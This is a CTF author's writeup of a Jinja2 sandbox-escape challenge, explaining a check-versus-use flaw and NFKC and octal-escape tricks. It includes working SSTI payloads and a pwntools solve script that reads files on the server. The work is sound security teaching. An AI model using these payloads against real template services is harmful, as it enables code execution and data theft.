---
title: "LetMeOut: one check-versus-use bug, twice, in a Jinja2 jail"
date: 2026-12-05 13:00:00 +0600
series: "Challenges I wrote"
platform: "HI Cyber Con 2026 CTF"
summary: "The author's writeup of my pwn challenge for the HI Cyber Con 2026 CTF: a Jinja2 renderer behind an ASCII filter, a three-letter budget and a 170-character cap. The sandbox checks one form of a name and fetches another, and the filter in front of it makes the same mistake. Plus the bypass that nearly shipped."
description: "The author's writeup of my pwn challenge for the HI Cyber Con 2026 CTF: a Jinja2 renderer behind an ASCII filter, a three-letter budget and a 170-character cap. The sandbox checks one form of a name and fetches another, and the filter in front of it makes the same mistake. Plus the bypass that nearly shipped."
tags: ["pwn", "pyjail"]
teaser: "A Jinja2 jail where the sandbox checks one form of a name and fetches another, and the filter in front of it makes the same mistake."
---

<details class="toc" markdown="1">
<summary>Contents</summary>

* TOC
{:toc}

</details>

{% raw %}
**Challenge:** LetMeOut · pwn (pyjail) · hard · HI Cyber Con 2026 CTF, run by Hidden Investigations (30 Oct to 1 Nov 2026). I wrote it. This is the intended solution, followed by the build history, including a bypass that nearly shipped.

> This is just a calculator, Try {{ 1+1 }}

The handout is the whole Docker stack with a fake flag. Each connection gets a Jinja2 template renderer behind two layers of defence: the jail's own line filter, and under it Jinja2's `SandboxedEnvironment`, the library's built-in defence against exactly this kind of attack. Both fall to the same shape of bug: something is checked in one form and used in another, and nothing makes the two agree. Spotting that the second wall has the same gap as the first is most of the challenge.

## The jail

The whole service is one short file:

```python
import random
import resource
import unicodedata
from jinja2.sandbox import SandboxedEnvironment

NAMES = ("buff", "cuff", "duff", "guff", "huff", "luff",
         "muff", "puff", "ruff", "tuff")

class Tag(str):
    __slots__ = ()
    def __str__(self) -> str:
        return unicodedata.normalize("NFKC", self)

def rich(value) -> Tag:
    return Tag(value)

def plain(value) -> str:
    return str(Tag(value))

def main() -> None:
    resource.setrlimit(resource.RLIMIT_CPU, (5, 5))
    read, write = input, print
    size, unique, sandbox = len, set, SandboxedEnvironment
    max_len, max_letters = 170, 3
    filters = dict(zip(random.sample(NAMES, 2), (rich, plain)))

    for _ in range(32):
        write("> ", end="", flush=True)
        try:
            layout = read()
        except (EOFError, UnicodeDecodeError):
            return
        rendered = ""

        if (
            layout.isascii()
            and size(layout) <= max_len
            and size(unique(c for c in layout if c.isalpha())) <= max_letters
        ):
            try:
                env = sandbox()
                env.globals.clear()
                env.filters.clear()
                env.filters.update(filters)
                rendered = env.from_string(layout).render()
            except Exception:
                rendered = ""

        write(rendered, flush=True)
```

Before dropping privileges, the entrypoint writes the flag to `/flags/<8 random hex>` next to three decoy files with the same naming scheme and permissions, then deletes `/flag.txt`. The image has no shell at all. Put together:

| Rule | Effect |
|---|---|
| `isascii()` | no Unicode in the line you type |
| at most 170 characters | no room for the textbook object-graph walk |
| at most 3 distinct letters, case-sensitive | no identifiers written in English |
| any failure prints an empty line | a gate violation, a syntax error, a `SecurityError` and a missing attribute all look the same |
| 32 lines per connection | room for probes, recon and a few reads |
| two filters with random names from the `?uff` pool | redrawn on every connection, and only one returns a `Tag` |
| flag at `/flags/<random hex>`, plus 3 decoys | the name only exists on the live instance |

## Mapping the gates

The first lines confirm the obvious: `{{1+1}}` renders `2` and `{{ "hi" }}` renders `hi`. The only signal is whether a line renders anything, so test each gate on both sides with literals, which render visibly when they pass:

| Payload | Response | What it shows |
|---|---|---|
| 170 × `A`, then 171 × `A` | echoed, then empty | the length cap is 170 |
| `{{ "abc" }}`, then `{{ "abcd" }}` | `abc`, then empty | 3 distinct letters are allowed |
| `{{ "aaabbbccc" }}` | `aaabbbccc` | it counts distinct letters, not total |
| `{{ "😀" }}` | empty | the ASCII check on its own, since an emoji has no letters |
| `{{ (0).__doc__ }}` | empty | the sandbox blocks dunders, as it should |

The last row matters. Every classic Jinja2 SSTI payload, `''.__class__.__mro__[1].__subclasses__()` and friends, dies on `is_safe_attribute`, which refuses any name that starts with `_`. If there's a bug, it lives somewhere that check doesn't look.

## The sandbox checks one string and fetches another

`SandboxedEnvironment` is open source, so stop guessing payloads and read how it decides. This is `getitem` in Jinja2 3.1.6:

```python
def getitem(self, obj, argument):
    try:
        return obj[argument]
    except (TypeError, LookupError):
        if isinstance(argument, str):
            try:
                attr = str(argument)                               # (1) used for the lookup
            except Exception:
                pass
            else:
                try:
                    value = getattr(obj, attr)
                except AttributeError:
                    pass
                else:
                    fmt = self.wrap_str_format(value)
                    if fmt is not None:
                        return fmt
                    if self.is_safe_attribute(obj, argument, value):  # (2) checked: the raw argument
                        return value
                    return self.unsafe_undefined(obj, argument)
    return self.undefined(obj=obj, name=argument)
```

The attribute is fetched with `str(argument)`, but the safety check runs on `argument` itself. For a plain string those are the same thing. For a `str` subclass with its own `__str__` they don't have to be. The target is now precise: an object that is still a `str` (or this branch never runs), where `str(x) == "__builtins__"` but `x.startswith("_")` is false. The `attr` filter isn't a second way in, by the way: it goes through `Environment.getattr`, which uses one value for both the lookup and the check. The filters are cleared anyway.

After `env.globals.clear()` and `env.filters.clear()`, the only objects a template can reach are the two registered filters, and one of them hands out exactly that object: `Tag`, whose `__str__` returns `unicodedata.normalize("NFKC", self)`. NFKC folds compatibility characters such as fullwidth forms, circled letters and Roman numerals down to plain ASCII. `＿` (U+FF3F, FULLWIDTH LOW LINE) folds to `_` but isn't `_`, so `Tag("＿_str__")` passes both `startswith("_")` and `startswith("__")`, while `str()` of it is `__str__`. Only the first underscore needs to be a look-alike.

Normalising user-supplied text with NFKC is something real applications do, for usernames, search and deduplication. Running a security check on the value from before normalisation is exactly the kind of mistake a real codebase can make without anyone planting it.

## Smuggling the look-alike past isascii()

`＿` can't be typed: `isascii()` rejects the line before Jinja sees it. But this is the same shape of problem again, one layer further out. The jail checks the raw line, so does anything transform the source after that check? Yes: Jinja2's lexer decodes every string literal with `.encode("ascii", "backslashreplace").decode("unicode-escape")`. The six ASCII characters `＿` pass the gate, and the lexer turns them into the real fullwidth low line afterwards.

That gives a probe. Only the filter that returns a `Tag` can reach `__str__`, and since both filters answer `{{ 0|name }}` identically, existence proves nothing. The probe has to be the bypass itself:

```
{{(0|ruff)["＿_\163\164\162__"|ruff]}}
```

`\163\164\162` is `str` in octal, for reasons in the next section. If `ruff` is this connection's `Tag` filter, this renders a bound method; otherwise it renders nothing. Walk the pool until one renders. The name changes on every connection, so everything after this runs in the same session that found it.

The pool is built so that rerolling doesn't help. A gate you can reroll by reconnecting is only as strong as its weakest draw, so every name is `?uff` and always costs exactly `{?, u, f}`. There's no cheap name worth fishing for.

## Why octal

The letter budget is already gone: `ruff` spends `{r, u, f}` and `＿` spends `{u, f}`, three letters between them. Yet the exploit still has to say `str`, `builtins`, `__import__`, `os`, `listdir`, `open`, `read` and a filename. So the real question is whether Jinja's string literals can spell arbitrary text using only punctuation and digits.

They use Python's escape grammar, and it can: an octal escape is a backslash and up to three digits, and digits aren't letters. Every other form costs one:

| Encoding | Example | Extra letter | Result |
|---|---|---|---|
| octal | `\163\164\162` | none | renders |
| hex | `\x73\x74\x72` | `x` | 4 letters, rejected |
| 8-digit Unicode | `\U0000ff3f` | `U`, distinct from `u` | 4 letters, rejected |

Octal can't reach U+FF3F, though. Three octal digits top out at `\377`, which is 255. So the one character that has to be a look-alike is spelled `＿`, the only form that reaches it, and everything else is spelled in octal, the only form that costs nothing. Octal escapes also vary in width: anything below 64 (digits, `/`) needs two digits, while letters and `_` need three, which is why the final payload's length depends on the filename.

## One hop to __builtins__

The probe hands back a bound method, `Tag.__str__`. The textbook next step is `__globals__["__builtins__"]`, but that's two hops, and a recon payload built that way comes to 206 characters. There's a shorter route that depends on what's actually in hand. `Tag.__str__` is a function written in Python, and in CPython every Python function carries its own `__builtins__` attribute, a direct reference to the builtins dictionary. A bound method forwards attributes it doesn't have to its function, so `__str__.__builtins__` lands on the same dictionary in one hop. (This is also why the object is `0|ruff` and not just `0`: `int.__str__` is a C slot wrapper with no `__builtins__`.)

Past that point, most names don't need the trick at all. `__builtins__` is a real `dict`, so `getitem`'s very first line, `obj[argument]`, succeeds for keys like `__import__` and `open`, and the safety check never runs. No look-alike is needed for them, and their underscores can be typed literally, one character each, instead of four in octal. `listdir` and `read` are ordinary attributes with no leading underscore, so they pass the check honestly. Typing those dict-key underscores literally saves exactly the 12 characters the recon payload needs:

```
{{(0|ruff)["＿_\163\164\162__"|ruff]["＿_\142\165\151\154\164\151\156\163__"|ruff]["__\151\155\160\157\162\164__"]("\157\163")["\154\151\163\164\144\151\162"]()}}
```

That is `(0|ruff).__str__.__builtins__["__import__"]("os")["listdir"]()`, 170 characters, exactly the cap, using three distinct letters. It returns four names:

```
['f9abc5fe', '8c578fca', '3aabac75', '944d1fa4']
```

## Reading the flag

The read has the same shape, with `open` and `read` in place of `__import__` and `listdir`, and the filename encoded in octal at runtime. One of the four files holds the flag:

| File | Response |
|---|---|
| `f9abc5fe` | `not the flag you're looking for` |
| `8c578fca` | `not the flag you're looking for` |
| `3aabac75` | `hiCTF{__^_^__n0rm4l1z3_b3f0r3_y0u_tru5t__>_<__}` |

The decoys share the naming scheme and the permissions, so only reading tells them apart. The filenames are minted once per container boot and stay the same across connections, while the filter name changes. In the worst case a solve takes 10 probes, 1 recon and 4 reads: 15 of the 32 lines. The whole thing, automated:

```python
import re
import sys
from pwn import context, remote

context.log_level = "error"
BS = chr(92)
NAMES = ("buff", "cuff", "duff", "guff", "huff", "luff",
         "muff", "puff", "ruff", "tuff")

def octal(text):
    return "".join(BS + ("%o" if ord(c) < 0o100 else "%03o") % ord(c) for c in text)

def attr(f, dunder):    # goes through is_safe_attribute: look-alike first underscore
    return '["' + BS + "uff3f_" + octal(dunder) + '__"|' + f + "]"

def key(name):          # a real dict key or a plain attribute: underscores stay literal
    core = name.strip("_")
    lead = len(name) - len(name.lstrip("_"))
    trail = len(name) - len(name.rstrip("_"))
    return '["' + "_" * lead + octal(core) + "_" * trail + '"]'

def builtins_of(f):
    return "{{(0|" + f + ")" + attr(f, "str") + attr(f, "builtins")

def send(io, payload):
    io.sendline(payload.encode())
    resp = io.recvrepeat(0.4).decode("utf-8", "replace")
    return resp[:-2] if resp.endswith("> ") else resp   # strip the next prompt

io = remote(sys.argv[1], int(sys.argv[2]))
io.recvuntil(b"> ")

f = next(n for n in NAMES
         if "bound method" in send(io, "{{(0|" + n + ")" + attr(n, "str") + "}}"))
listing = send(io, builtins_of(f) + key("__import__") + '("' + octal("os") + '")'
                   + key("listdir") + "()}}")
for name in re.findall(r"'([0-9a-f]{8})'", listing):
    out = send(io, builtins_of(f) + key("open") + '("' + octal(name) + '")'
                   + key("read") + "()}}")
    if "hiCTF{" in out:
        print(out.strip())
        break
```

## What doesn't work

| Attempt | Why it fails |
|---|---|
| a real dunder, `(0).__doc__` | `is_safe_attribute` sees the leading `_` |
| a dunder fully in octal, `"\137\137\163\164\162\137\137"` | decodes to a real `__str__`, blocked the same way |
| the look-alike anywhere but first, `"_＿\163\164\162__"` | the raw string still starts with `_` |
| typing `＿`, circled letters or Roman numerals directly | non-ASCII, rejected before Jinja runs |
| the `attr` and `map` filters, the `set` and `for` tags | filters are cleared, and tags cost letters |
| `__globals__["__builtins__"]` | 206 characters |
| `os.system("nl *")`, the cheapest shell glob | 182 characters, and there's no shell in the image |
| `listdir()` and `open()` inlined in one payload | 305 characters |
| dumping `__main__` globals or `__builtins__` | renders a large dictionary with no flag in it |
| raising the jail's limits through `__globals__` | the write works, but the gate doesn't read globals (see below) |
| hardcoding a filter name | works on about one connection in ten |
| guessing the filename | 8 random hex characters, and a wrong guess is silent |

## How it got here

LetMeOut went through ten revisions, and two of them were completely bypassable. Both were caught by auditing, not by intuition.

It started as a deliberate crossover of three AlpacaHack Daily challenges: *jinjail* (the `getitem` gap through a `str` subclass), *Not so Pyfxxk* (`isascii()` plus a cap on distinct letters, payloads rebuilt from octal) and *Super Short System Exit* (NFKC look-alikes under a size limit). The goal was that reproducing any one published writeup would not solve it, and the design rule was that each gate has to close a door the other two leave open:

| Remove this | and it collapses to |
|---|---|
| `isascii()` | circled letters typed directly: the first prototype was exactly that, in 45 characters |
| the letter cap | identifiers spelled in plain English |
| the length cap | a shell glob in one line, with no recon |

**Silence wasn't the hardening I thought it was.** Early on I removed the banner and all error text, then realised the handout is a complete copy of the service: a player rebuilds it, gets full tracebacks locally, and loses nothing. What actually forces the solve onto the live instance is randomness that doesn't exist in a replica, the per-connection filter name and the per-boot flag filename. The first version of the per-connection name was broken in its own way: the jail still read one line per connection, so you learned the name and the connection closed. Hence the 32-line session.

**The bypass that nearly shipped.** The win condition is reaching the jail's own process, and an earlier version of the loop read its limits from module globals on every line:

```python
if (layout.isascii()
        and len(layout) <= MAX_LEN
        and len(set(c for c in layout if c.isalpha())) <= MAX_LETTERS):
```

`__globals__` is a plain dict, and `update` has no leading underscore, so the sandbox hands it over. Two setup lines raised both limits, and then a shell glob won outright, with no probing and no recon. Swapping out `len` through `__builtins__` did the same. Blocklisting `update` would have been whack-a-mole, with `setdefault` right next to it. The real fix was an invariant: nothing the gate reads may live anywhere the player can write to. The limits, `len`, `set`, the sandbox class and the filter table are copied into locals before the first line, and every line gets a fresh environment. Writes to `__main__` and `__builtins__` still succeed; they just don't touch anything the gate uses.

**Every number is measured, and I still got them wrong twice.** The length cap is set against the cheapest unintended route. `cat *` turned out not to be the cheapest shell glob: `nl *` and `od *` are shorter, so the first cap had less margin than I'd claimed. Later I noticed that the dict-key underscores never needed octal at all. That saved 12 characters on the intended payload, and on every unintended route that goes through `__import__` too, so the floor moved by the same amount and the cap came down from 182 to 170, still exactly the recon payload's length. On top of that, the image has no `/bin/sh`, so the shell-glob routes are dead twice over.

**Decoys came last.** With one file in `/flags`, `listdir()` and "which file is the flag" were the same question. Three decoys make reading a small search of its own, while the worst case stays well inside the 32-line budget.

What I took from building it: a jail that gives the player a route into its own process has to treat every piece of its own state as attacker-writable, and a cost you assumed is not a cost you measured.

## Takeaways

- When a check and a use see different forms of the same value, look for whatever transforms it in between. Here it happened twice: `str()` between the sandbox's check and its lookup, and the lexer's escape decoding between the jail's filter and Jinja.
- Read the library. Probing from outside tells you a door is locked; only the source tells you whether the lock has a flaw.
- Under a character budget, ask what the grammar can express with what's free. Digits were free, so octal it was.
{% endraw %}
